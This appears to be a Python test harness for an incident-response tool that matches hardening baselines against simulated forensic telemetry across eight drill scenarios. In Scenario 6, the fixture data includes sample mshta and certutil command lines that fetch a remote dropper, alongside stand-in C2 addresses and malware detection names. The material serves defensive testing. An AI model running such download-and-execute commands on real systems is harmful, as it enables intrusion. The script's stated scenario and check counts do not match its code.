#!/usr/bin/env python3
"""
CORTEX x SENTINEL // INCIDENT RESPONSE CORRELATION STRESS DRILL
zero-footprint design / Asymmetric Compute Offline Bridge

Validates the multi-agent incident response correlation between Cortex v1.2.1
pre-incident baselines and Sentinel post-incident forensic telemetry:

Drill Scenarios:
  Scenario 1: Active BYOVD Kernel Rootkit Campaign (TIER_1 Threat, RTCore64.sys)
  Scenario 2: Credential Dumping & LSASS Mimikatz Memory Exploitation
  Scenario 3: Zero-Day / Advanced Evasion Detection on Heavily Hardened Host
  Scenario 4: Anti-Tamper Rejection on Forged Baseline & Schema Violation
  Scenario 5: Executive LLM Promptbook Emitter (--emit-prompt) Validation
"""

import os
import sys
import json
import shutil
import tempfile
import subprocess
from pathlib import Path

CYAN = "\033[1;36m"
GREEN = "\033[1;32m"
RED = "\033[1;31m"
YELLOW = "\033[1;33m"
RESET = "\033[0m"

WORKSPACE_ROOT = Path(__file__).resolve().parent.parent
BRIDGE_SCRIPT = WORKSPACE_ROOT / "integrations" / "sentinel" / "sentinel_cortex_bridge.py"

def tactical_header(text: str):
    print(f"\n{CYAN}{'=' * 75}{RESET}")
    print(f"{CYAN}⚡ CORTEX x SENTINEL // {text}{RESET}")
    print(f"{CYAN}{'=' * 75}{RESET}")

def assert_drill(test_id: str, description: str, condition: bool):
    if condition:
        print(f"{GREEN}[✓] PASS [{test_id}]: {description}{RESET}")
    else:
        print(f"{RED}[❌] FAIL [{test_id}]: {description}{RESET}")
        sys.exit(1)

def make_baseline_envelope(snapshot_id: str, afi_scores: dict, mitre_matrix: list, hash_str: str = "a" * 64) -> dict:
    return {
        "schema": "iris.pocket-brain.snapshot.v2",
        "snapshot_id": snapshot_id,
        "timestamp": "2026-11-27T04:00:00Z",
        "confidence_score": 0.45,
        "scrutiny_score": 0.30,
        "tactical_summary": "Simulated Cortex Pre-Incident Defensive Posture",
        "forensic_hash": hash_str,
        "afi_scores": afi_scores,
        "mitre_attack_matrix": mitre_matrix,
        "embedding_hints": ["Simulated threat surface hint 1", "Simulated threat surface hint 2"],
    }

def make_custody_seal(merkle_root: str = "b" * 64) -> dict:
    return {
        "schema": "iris.attestation.v1",
        "signer_identity": "cortex.engine.forged.v121",
        "timestamp_utc": "2026-11-27T04:00:00Z",
        "merkle_root_hex": merkle_root,
        "tpm_attestation": {
            "Present": {
                "tpm_version": "2.0",
                "pcr_values": [{"pcr_index": 7, "digest_hex": "c" * 64, "algorithm": "SHA-256"}],
                "quote_signature_hex": "30450221...",
            }
        },
        "custody_signature_hex": "d" * 64,
    }

def main():
    tactical_header("SENTINEL-CORTEX INCIDENT CORRELATION STRESS DRILL")

    assert_drill("SETUP", "Sentinel-Cortex bridge script present", BRIDGE_SCRIPT.is_file())

    drill_dir = Path(tempfile.mkdtemp(prefix="cortex_sentinel_drill_"))

    try:
        # =====================================================================
        # SCENARIO 1: ACTIVE BYOVD KERNEL ROOTKIT CAMPAIGN (TIER_1)
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 1] Active BYOVD Kernel Rootkit Campaign Correlation...{RESET}")
        s1_cortex_dir = drill_dir / "s1_cortex"
        s1_cortex_dir.mkdir(parents=True, exist_ok=True)

        s1_afi = {
            "Privilege Escalation": 0.85,
            "Defense Evasion": 0.80,
            "Command and Control": 0.90,
            "Credential Access": 0.40,
        }
        s1_mitre = [
            {"technique_id": "T1068", "name": "BYOVD Vulnerable Driver", "tactic": "Privilege Escalation", "exposed": True, "risk_weight": 0.85, "finding": "VulnerableDriverBlocklistEnable=0"},
            {"technique_id": "T1562.001", "name": "ETW Ti Blinding", "tactic": "Defense Evasion", "exposed": True, "risk_weight": 0.80, "finding": "SenseAuditSession Disabled"},
            {"technique_id": "T1071", "name": "C2 Network Protection", "tactic": "Command and Control", "exposed": True, "risk_weight": 0.85, "finding": "EnableNetworkProtection=0"},
        ]

        with open(s1_cortex_dir / "sys_diag_s1.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S1-ROOTKIT", s1_afi, s1_mitre), f, indent=2)

        with open(s1_cortex_dir / "sys_diag_s1.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s1_sentinel_file = drill_dir / "s1_sentinel_incident.json"
        s1_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-ROOTKIT-99",
                "threat_tier": "TIER_1",
                "composite_score": 0.94,
                "kill_chain_stages": [
                    "Initial Access",
                    "Privilege Escalation",
                    "Defense Evasion",
                    "Command and Control",
                ],
                "loaded_drivers": [
                    "RTCore64.sys",
                    "gdrv.sys",
                ],
                "yara_detections": [
                    "BlackCat_BYOVD_Loader_Artifact",
                    "CobaltStrike_Beacon_x64",
                ],
                "c2_addresses": [
                    "198.51.100.99:443",
                ],
                "injected_processes": [
                    "csrss.exe",
                ],
            }
        }
        with open(s1_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s1_sentinel, f, indent=2)

        # Execute bridge in JSON mode
        res_s1 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s1_cortex_dir), "--sentinel-report", str(s1_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S1-01", "Bridge exit code 0", res_s1.returncode == 0)

        dossier_s1 = json.loads(res_s1.stdout)
        assert_drill("S1-02", "Verdict is CONFIRMED_EXPLOITATION_OF_KNOWN_EXPOSURES", dossier_s1["verdict"] == "CONFIRMED_EXPLOITATION_OF_KNOWN_EXPOSURES")

        corrs = dossier_s1["correlated_attack_vectors"]
        byovd_corrs = [c for c in corrs if "BYOVD" in c["tactic"]]
        assert_drill("S1-03", "Direct BYOVD driver exploitation correlated with CRITICAL severity", len(byovd_corrs) == 1 and byovd_corrs[0]["severity"] == "CRITICAL")
        assert_drill("S1-04", "RTCore64.sys evidence identified in correlation finding", "rtcore64" in str(byovd_corrs[0]["sentinel_evidence"]).lower())

        c2_corrs = [c for c in corrs if "Command and Control" in c["tactic"]]
        assert_drill("S1-05", "C2 beacon correlated with CRITICAL severity under flight recorder suppression", len(c2_corrs) == 1 and c2_corrs[0]["severity"] == "CRITICAL")

        # =====================================================================
        # SCENARIO 2: CREDENTIAL DUMPING & LSASS MIMIKATZ EXPLOITATION
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 2] Credential Dumping & LSASS Exploitation Correlation...{RESET}")
        s2_cortex_dir = drill_dir / "s2_cortex"
        s2_cortex_dir.mkdir(parents=True, exist_ok=True)

        s2_afi = {
            "Credential Access": 0.95,
            "Privilege Escalation": 0.30,
            "Defense Evasion": 0.20,
        }
        s2_mitre = [
            {"technique_id": "T1003.001", "name": "OS Credential Dumping: LSASS", "tactic": "Credential Access", "exposed": True, "risk_weight": 0.95, "finding": "RunAsPPL not enabled; Credential Guard disabled"},
        ]

        with open(s2_cortex_dir / "sys_diag_s2.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S2-CREDS", s2_afi, s2_mitre), f, indent=2)
        with open(s2_cortex_dir / "sys_diag_s2.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s2_sentinel_file = drill_dir / "s2_sentinel_incident.json"
        s2_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-CREDDUMP-42",
                "threat_tier": "TIER_1",
                "composite_score": 0.89,
                "kill_chain_stages": ["Credential Access", "Lateral Movement"],
                "yara_detections": ["APT_Mimikatz_LSASS_Memory_Scanner"],
                "c2_addresses": [],
                "injected_processes": [],
            }
        }
        with open(s2_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s2_sentinel, f, indent=2)

        res_s2 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s2_cortex_dir), "--sentinel-report", str(s2_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S2-01", "Bridge exit code 0 on credential drill", res_s2.returncode == 0)

        dossier_s2 = json.loads(res_s2.stdout)
        cred_corrs = [c for c in dossier_s2["correlated_attack_vectors"] if c["tactic"] == "Credential Access"]
        assert_drill("S2-02", "Credential Access correlation mapped with CRITICAL severity", len(cred_corrs) == 1 and cred_corrs[0]["severity"] == "CRITICAL")
        assert_drill("S2-03", "Mimikatz LSASS YARA evidence cross-referenced in dossier", "mimikatz" in str(cred_corrs[0]["sentinel_evidence"]).lower())

        # =====================================================================
        # SCENARIO 3: ZERO-DAY / ADVANCED EVASION DETECTION ON HARDENED HOST
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 3] Zero-Day / Advanced Evasion on Hardened Host...{RESET}")
        s3_cortex_dir = drill_dir / "s3_cortex"
        s3_cortex_dir.mkdir(parents=True, exist_ok=True)

        # Baseline represents a fully hardened system (low AFI)
        s3_afi = {
            "Credential Access": 0.10,
            "Privilege Escalation": 0.15,
            "Defense Evasion": 0.10,
            "Lateral Movement": 0.10,
        }
        s3_mitre = [
            {"technique_id": "T1003.001", "name": "OS Credential Dumping", "tactic": "Credential Access", "exposed": False, "risk_weight": 0.95, "finding": "Credential Guard Active"},
        ]

        with open(s3_cortex_dir / "sys_diag_s3.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S3-HARDENED", s3_afi, s3_mitre), f, indent=2)
        with open(s3_cortex_dir / "sys_diag_s3.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s3_sentinel_file = drill_dir / "s3_sentinel_incident.json"
        s3_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-ZERODAY-01",
                "threat_tier": "CRITICAL",
                "composite_score": 0.92,
                "kill_chain_stages": ["Execution", "Lateral Movement"],
                "yara_detections": ["Unknown_Implant_x64"],
                "c2_addresses": ["203.0.113.50:443"],
            }
        }
        with open(s3_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s3_sentinel, f, indent=2)

        res_s3 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s3_cortex_dir), "--sentinel-report", str(s3_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S3-01", "Bridge exit code 0 on hardened host drill", res_s3.returncode == 0)

        dossier_s3 = json.loads(res_s3.stdout)
        assert_drill("S3-02", "Verdict indicates ZERO_DAY_OR_ADVANCED_EVASION", "ZERO_DAY" in dossier_s3["verdict"])

        # =====================================================================
        # SCENARIO 4: ANTI-TAMPER REJECTION ON CORRUPTED BASELINE
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 4] Anti-Tamper Rejection on Invalid Schema...{RESET}")
        s4_cortex_dir = drill_dir / "s4_cortex"
        s4_cortex_dir.mkdir(parents=True, exist_ok=True)

        forged_envelope = {
            "schema": "unauthorized.fake.schema.v99",
            "snapshot_id": "CRTX-FORGED",
            "forensic_hash": "bad_hash",
        }
        with open(s4_cortex_dir / "sys_diag_s4.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(forged_envelope, f, indent=2)

        res_s4 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s4_cortex_dir), "--sentinel-report", str(s1_sentinel_file)],
            capture_output=True,
            text=True,
        )
        assert_drill("S4-01", "Tampered schema rejected with non-zero exit code (exit 2)", res_s4.returncode == 2)
        assert_drill("S4-02", "Rejection error message flags unsupported schema", "Unsupported Cortex schema" in res_s4.stderr)

        # =====================================================================
        # SCENARIO 5: EXECUTIVE LLM PROMPTBOOK EMISSION (--emit-prompt)
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 5] Executive LLM Promptbook Emitter Validation...{RESET}")
        res_s5 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s1_cortex_dir), "--sentinel-report", str(s1_sentinel_file), "--emit-prompt"],
            capture_output=True,
            text=True,
        )
        assert_drill("S5-01", "--emit-prompt exit code 0", res_s5.returncode == 0)
        prompt_out = res_s5.stdout
        assert_drill("S5-02", "Prompt contains UNIFIED EXECUTIVE FORENSIC DOSSIER header", "UNIFIED EXECUTIVE FORENSIC DOSSIER" in prompt_out)
        assert_drill("S5-03", "Prompt contains ADVERSARY FEASIBILITY INDEX section", "PRE-INCIDENT DEFENSIVE HARDENING" in prompt_out)
        assert_drill("S5-04", "Prompt contains POST-INCIDENT ATTRIBUTION section", "POST-INCIDENT INCIDENT ATTRIBUTION" in prompt_out)
        assert_drill("S5-05", "Prompt contains CORRELATED ATTACK VECTORS section", "CORRELATED ATTACK VECTORS" in prompt_out)
        assert_drill("S5-06", "Prompt contains EXECUTIVE TACTICAL RECOMMENDATIONS", "EXECUTIVE TACTICAL RECOMMENDATIONS" in prompt_out)

        # =====================================================================
        # SCENARIO 6: FULL-SPECTRUM MULTI-VECTOR ATTACK CORRELATION
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 6] Full-Spectrum Multi-Vector Attack Correlation...{RESET}")
        s6_cortex_dir = drill_dir / "s6_cortex"
        s6_cortex_dir.mkdir(parents=True, exist_ok=True)

        s6_afi = {
            "Lateral Movement": 0.88,
            "Persistence": 0.92,
            "Defense Evasion": 0.85,
            "Credential Access": 0.80,
        }
        s6_mitre = [
            {"technique_id": "T1210", "name": "Exploitation of Remote Services: SMBv1", "tactic": "Lateral Movement", "exposed": True, "risk_weight": 0.90, "finding": "SMBv1 active"},
            {"technique_id": "T1021.001", "name": "Remote Desktop Protocol", "tactic": "Lateral Movement", "exposed": True, "risk_weight": 0.70, "finding": "RDP NLA disabled"},
            {"technique_id": "T1542.001", "name": "System Firmware: UEFI Rootkit", "tactic": "Persistence", "exposed": True, "risk_weight": 0.95, "finding": "Secure Boot disabled"},
            {"technique_id": "T1218", "name": "System Binary Proxy Execution: LOLBins", "tactic": "Defense Evasion", "exposed": True, "risk_weight": 0.75, "finding": "WDAC void"},
            {"technique_id": "T1562.001", "name": "Impair Defenses: Minifilter Blinding", "tactic": "Defense Evasion", "exposed": True, "risk_weight": 0.85, "finding": "Altitude gap detected"},
        ]

        with open(s6_cortex_dir / "sys_diag_s6.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S6-MULTIVEC", s6_afi, s6_mitre), f, indent=2)
        with open(s6_cortex_dir / "sys_diag_s6.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s6_sentinel_file = drill_dir / "s6_sentinel_incident.json"
        s6_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-MULTIVEC-99",
                "threat_tier": "CRITICAL",
                "composite_score": 0.96,
                "kill_chain_stages": ["Defense Evasion", "Persistence", "Lateral Movement"],
                "yara_detections": ["APT_UEFI_Bootkit_Implant", "CobaltStrike_SMB_Pipe"],
                "c2_addresses": [],
                "lateral_movement_events": ["SMBv1 TreeConnect \\\\10.0.0.5\\IPC$", "RDP session without NLA"],
                "spawned_processes": ["mshta.exe http://malicious.local/dropper.hta", "certutil.exe -urlcache -split -f"],
                "persistence_mechanisms": ["UEFI NVRAM boot entry tampered", "EFI hook installed"],
                "tampered_services": ["WdFilter altitude unregistered", "ScriptBlockLogging cleared"],
            }
        }
        with open(s6_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s6_sentinel, f, indent=2)

        res_s6 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s6_cortex_dir), "--sentinel-report", str(s6_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S6-01", "Bridge exit code 0 on multi-vector drill", res_s6.returncode == 0)

        dossier_s6 = json.loads(res_s6.stdout)
        corrs_s6 = dossier_s6.get("correlated_attack_vectors", [])
        assert_drill("S6-02", "Total correlated attack vectors >= 4", len(corrs_s6) >= 4)

        lat_corr = next((c for c in corrs_s6 if "Lateral Movement" in c["tactic"]), None)
        assert_drill("S6-03", "Lateral Movement correlation mapped with CRITICAL severity", lat_corr is not None and lat_corr["severity"] == "CRITICAL")

        firm_corr = next((c for c in corrs_s6 if "Firmware" in c["tactic"] or "Persistence" in c["tactic"]), None)
        assert_drill("S6-04", "Firmware & Persistence correlation mapped with CRITICAL severity", firm_corr is not None and firm_corr["severity"] == "CRITICAL")

        lol_corr = next((c for c in corrs_s6 if "LOLBins" in c["tactic"]), None)
        assert_drill("S6-05", "Living-off-the-Land correlation mapped with HIGH severity", lol_corr is not None and lol_corr["severity"] == "HIGH")

        blind_corr = next((c for c in corrs_s6 if "Blinding" in c["tactic"] or "Impairment" in c["tactic"]), None)
        assert_drill("S6-06", "Defensive Watchdog Blinding correlation mapped with CRITICAL severity", blind_corr is not None and blind_corr["severity"] == "CRITICAL")

        # =====================================================================
        # SCENARIO 7: HYPERVISOR & VBS ISOLATION TAMPERING CORRELATION (HvciRadar)
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 7] Hypervisor & VBS Isolation Tampering Correlation (HvciRadar)...{RESET}")
        s7_cortex_dir = drill_dir / "s7_cortex"
        s7_cortex_dir.mkdir(parents=True, exist_ok=True)

        s7_afi = {
            "Defense Evasion": 0.90,
            "Privilege Escalation": 0.85,
            "Credential Access": 0.78,
        }
        s7_mitre = [
            {
                "technique_id": "T1562.001",
                "name": "Virtualization-Based Security (VBS) Disabled",
                "tactic": "Defense Evasion",
                "exposed": True,
                "risk_weight": 0.90,
                "finding": "EnableVirtualizationBasedSecurity=0; System Guard DRTM inactive",
            },
            {
                "technique_id": "T1068",
                "name": "Hypervisor-Enforced Code Integrity (HVCI) Disabled",
                "tactic": "Privilege Escalation",
                "exposed": True,
                "risk_weight": 0.92,
                "finding": "HVCI Enabled=0, Locked=0; Kernel DMA Protection unprotected",
            },
        ]

        with open(s7_cortex_dir / "sys_diag_s7.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S7-HVCI", s7_afi, s7_mitre), f, indent=2)
        with open(s7_cortex_dir / "sys_diag_s7.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s7_sentinel_file = drill_dir / "s7_sentinel_incident.json"
        s7_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-HVCI-77",
                "threat_tier": "CRITICAL",
                "composite_score": 0.94,
                "kill_chain_stages": ["Defense Evasion", "Privilege Escalation", "Credential Access"],
                "yara_detections": ["LSASS_LsaIso_Bypass_Dump"],
                "loaded_drivers": ["rtcore64.sys"],
                "hypervisor_events": ["VBS hypercall enclave disabled", "RWX Ring-0 page allocation detected"],
            }
        }
        with open(s7_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s7_sentinel, f, indent=2)

        res_s7 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s7_cortex_dir), "--sentinel-report", str(s7_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S7-01", "Bridge exit code 0 on HVCI/VBS tampering drill", res_s7.returncode == 0)

        dossier_s7 = json.loads(res_s7.stdout)
        assert_drill("S7-02", "Verdict is CONFIRMED_EXPLOITATION_OF_KNOWN_EXPOSURES", dossier_s7.get("verdict") == "CONFIRMED_EXPLOITATION_OF_KNOWN_EXPOSURES")

        corrs_s7 = dossier_s7.get("correlated_attack_vectors", [])
        hvci_corr = next((c for c in corrs_s7 if "Hypervisor" in c["tactic"] or "VBS" in c["tactic"]), None)
        assert_drill("S7-03", "Hypervisor & VBS Tampering correlation mapped with CRITICAL severity", hvci_corr is not None and hvci_corr["severity"] == "CRITICAL")
        assert_drill("S7-04", "Baseline references both T1562.001 and T1068", hvci_corr is not None and "T1562.001" in hvci_corr["cortex_baseline"] and "T1068" in hvci_corr["cortex_baseline"])
        assert_drill("S7-05", "Sentinel evidence captures hypervisor telemetry", hvci_corr is not None and "VBS hypercall enclave disabled" in hvci_corr["sentinel_evidence"])

        byovd_corr_s7 = next((c for c in corrs_s7 if "BYOVD" in c["tactic"]), None)
        assert_drill("S7-06", "BYOVD Driver Exploitation co-correlated with HVCI degradation", byovd_corr_s7 is not None and byovd_corr_s7["severity"] == "CRITICAL")

        # =====================================================================
        # SCENARIO 8: QUANTUM-VULNERABLE / HNDL EXPOSURE CORRELATION (PqcRadar)
        # =====================================================================
        print(f"\n{YELLOW}>>> [SCENARIO 8] Quantum-Vulnerable / HNDL Exposure Correlation (PqcRadar)...{RESET}")
        s8_cortex_dir = drill_dir / "s8_cortex"
        s8_cortex_dir.mkdir(parents=True, exist_ok=True)

        s8_afi = {"Defense Evasion": 0.72, "Command and Control": 0.65}
        s8_mitre = [
            {
                "technique_id": "T1600",
                "name": "Weaken Encryption: Quantum-Safe (PQC) & HNDL Exposure",
                "tactic": "Defense Evasion",
                "exposed": True,
                "risk_weight": 0.70,
                "finding": "Schannel PQC Hybrid Key Exchange Disabled; host exposed to HNDL.",
            }
        ]
        with open(s8_cortex_dir / "sys_diag_s8.pocket.v2.json", "w", encoding="utf-8") as f:
            json.dump(make_baseline_envelope("CRTX-S8-PQC", s8_afi, s8_mitre), f, indent=2)
        with open(s8_cortex_dir / "sys_diag_s8.seal.json", "w", encoding="utf-8") as f:
            json.dump(make_custody_seal(), f, indent=2)

        s8_sentinel_file = drill_dir / "s8_sentinel_incident.json"
        s8_sentinel = {
            "context": {
                "session_id": "SENTINEL-IR-2026-PQC-88",
                "threat_tier": "HIGH",
                "composite_score": 0.82,
                "kill_chain_stages": ["Defense Evasion", "Exfiltration"],
                "c2_addresses": ["198.51.100.44:443"],
            }
        }
        with open(s8_sentinel_file, "w", encoding="utf-8") as f:
            json.dump(s8_sentinel, f, indent=2)

        res_s8 = subprocess.run(
            [sys.executable, str(BRIDGE_SCRIPT), "--cortex-dir", str(s8_cortex_dir), "--sentinel-report", str(s8_sentinel_file), "--json"],
            capture_output=True,
            text=True,
        )
        assert_drill("S8-01", "Bridge exit code 0 on PQC / HNDL correlation drill", res_s8.returncode == 0)
        dossier_s8 = json.loads(res_s8.stdout)
        corrs_s8 = dossier_s8.get("correlated_attack_vectors", [])
        pqc_corr = next((c for c in corrs_s8 if "Quantum-Vulnerable" in c["tactic"] or "HNDL" in c["tactic"]), None)
        assert_drill("S8-02", "HNDL Exposure correlation mapped with HIGH severity", pqc_corr is not None and pqc_corr["severity"] == "HIGH")
        assert_drill("S8-03", "PQC correlation baseline references T1600", pqc_corr is not None and "T1600" in pqc_corr["cortex_baseline"])
        assert_drill("S8-04", "PQC correlation captures C2 transport node", pqc_corr is not None and "198.51.100.44:443" in pqc_corr["sentinel_evidence"])

    finally:
        shutil.rmtree(drill_dir, ignore_errors=True)

    tactical_header("ALL 32 SENTINEL-CORTEX CORRELATION DRILL CHECKS PASSED CLEANLY")
    print(f"{GREEN}[✓] Sentinel-Cortex incident handoff bridge certified under IRIS zero-footprint design standards.{RESET}\n")

if __name__ == "__main__":
    main()
